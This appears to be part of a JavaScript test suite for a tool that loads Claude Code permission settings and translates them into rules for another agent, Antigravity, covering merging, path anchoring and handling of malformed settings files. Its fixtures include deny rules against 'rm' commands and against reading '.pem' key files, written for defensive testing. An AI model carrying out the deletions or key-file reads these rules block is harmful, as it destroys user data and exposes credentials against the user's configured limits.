    const configDir = path.join(dir, 'config');
    const projectDir = path.join(dir, 'proj');
    const programData = path.join(dir, 'programdata');
    fs.mkdirSync(configDir, { recursive: true });
    fs.mkdirSync(path.join(projectDir, '.claude'), { recursive: true });
    fs.mkdirSync(path.join(programData, 'ClaudeCode'), { recursive: true });
    const userFile = path.join(configDir, 'settings.json');
    const userLocal = path.join(configDir, 'settings.local.json');
    const projectFile = path.join(projectDir, '.claude', 'settings.json');
    const projectLocal = path.join(projectDir, '.claude', 'settings.local.json');
    const managedFile = path.join(programData, 'ClaudeCode', 'managed-settings.json');
    fs.writeFileSync(userFile, JSON.stringify({ permissions: { allow: ['Bash(git status)'], deny: [] } }), 'utf8');
    fs.writeFileSync(userLocal, '[1, 2]', 'utf8');
    fs.writeFileSync(projectFile, JSON.stringify({ permissions: { allow: [], deny: ['Bash(rm *)'] } }), 'utf8');
    fs.writeFileSync(projectLocal, '{not json', 'utf8');
    fs.writeFileSync(managedFile, JSON.stringify({ permissions: { deny: ['Edit(/policy/**)'] } }), 'utf8');
    const env = { CLAUDE_AGY_TEST_ISOLATED: '1', CLAUDE_CONFIG_DIR: configDir, ProgramData: programData };

    const all = loadClaudePermissions({ cwd: projectDir, env, mode: 'all', platform: 'win32' });
    assert.equal(all.mode, 'all');
    assert.deepEqual(all.allow, ['command(regex:^git status$)'], 'CLAUDE_CONFIG_DIR names the user settings directory');
    assert.ok(all.deny.includes('command(rm)'));
    const managedDeny = translateClaudePermissionRule('Edit(/policy/**)', {
      platform: 'win32', listKind: 'deny', cwd: projectDir, settingsDir: path.dirname(managedFile),
    }).translatedAll;
    for (const rule of managedDeny) assert.ok(all.deny.includes(rule), `managed /path anchors at its own directory: ${rule}`);
    assert.deepEqual(all.sources, [userFile, projectFile, managedFile], 'files with only empty lists contribute nothing');
    assert.deepEqual(all.errors, [`Invalid Claude settings file ${userLocal}: expected JSON object`]);
    assert.ok(all.warnings.some((w) => w.startsWith(`Malformed JSON in Claude settings file ${projectLocal}: `)));
    assert.equal(all.warnings.some((w) => /Ignored 0/.test(w)), false, 'an empty project allow list is not reported');

    const linux = loadClaudePermissions({ cwd: projectDir, env, mode: 'all', platform: 'linux' });
    assert.equal(linux.sources.includes(managedFile), false, 'ProgramData is read only on Windows');

    const defaults = loadClaudePermissions({ cwd: projectDir, env, platform: 'linux' });
    assert.equal(defaults.mode, 'deny-ask');
    assert.deepEqual(defaults.allow, []);

    const noProject = loadClaudePermissions({ cwd: projectDir, env, mode: 'deny-ask', includeProjectSettings: false, platform: 'linux' });
    assert.equal(noProject.deny.includes('command(rm)'), false);
    assert.deepEqual(noProject.sources, []);

    const readOnly = loadClaudePermissions({ cwd: projectDir, env, mode: 'all', readOnly: true, platform: 'linux' });
    assert.deepEqual(readOnly.allow, []);
    assert.ok(readOnly.warnings.includes('Read-only mode applies deny/ask rules only; ignored 1 Claude permissions.allow rule(s) by design'));
  });
});

test('a synced deny rule Antigravity may not match is kept and reported', () => {
  const res = translateClaudePermissionRule('Read(//**/*.pem)', { ...WIN, listKind: 'deny' });
  assert.deepEqual(res.translatedAll, ['read_file(/**/*.pem)']);
  assert.equal(res.unenforced, true);
  assert.match(res.reason, /deny rule "Read\(\/\/\*\*\/\*\.pem\)" may not be enforced/);
});

test('a /path rule of project settings is anchored at the working directory by both rule loaders', async () => {
  await withTempDir(async (dir) => {
    const cwd = path.join(dir, 'proj');
    fs.mkdirSync(path.join(cwd, '.claude'), { recursive: true });
    fs.writeFileSync(path.join(cwd, '.claude', 'settings.json'), JSON.stringify({ permissions: { deny: ['Edit(/vault/**)'] } }), 'utf8');
    const env = { CLAUDE_AGY_TEST_ISOLATED: '1' };

    const synced = loadClaudePermissions({ cwd, env, homeDir: dir });
    const vault = path.join(cwd, 'vault').replaceAll('\\', '/');
    assert.ok(synced.deny.some((r) => r.includes(vault)), synced.deny.join(', '));

    const rules = loadClientRules({ cwd, env, homeDir: dir });
    const ctx = { cwd, home: dir, platform: /** @type {'win32'|'posix'} */ (process.platform === 'win32' ? 'win32' : 'posix') };
    assert.equal(decidePath('Edit', path.join(cwd, 'vault', 'a'), rules, ctx).decision, 'deny');
    assert.equal(decidePath('Edit', path.join(cwd, '.claude', 'vault', 'a'), rules, ctx).ruleMatched, false);
  });
});

test('permission sync refuses a run when user settings cannot be parsed', async () => {
  await withTempDir(async (dir) => {
    const configDir = path.join(dir, 'config');
    const cwd = path.join(dir, 'proj');
    fs.mkdirSync(configDir);
    fs.mkdirSync(cwd);
    fs.writeFileSync(path.join(configDir, 'settings.local.json'), '{"permissions":{"deny":["Bash(rm:*)"],}}', 'utf8');
    const marker = path.join(dir, 'spawned.log');
    const res = await runWrapperAsync(
      ['run', '--sync-claude-permissions', 'deny-ask', '--prompt-file', writePromptFile(dir, 'Sync.'), '--cwd', cwd, '--no-git-diff'],
      { env: { CLAUDE_CONFIG_DIR: configDir, FAKE_AGY_SPAWN_MARKER: marker } },
    );
    assert.equal(res.code, EXIT.USAGE_ERROR, res.stdout + res.stderr);
    assert.match(res.json.error, /Malformed JSON in Claude settings file .*settings\.local\.json.*Permission sync does not run/);
    assert.equal(fs.existsSync(marker), false);
  });
});
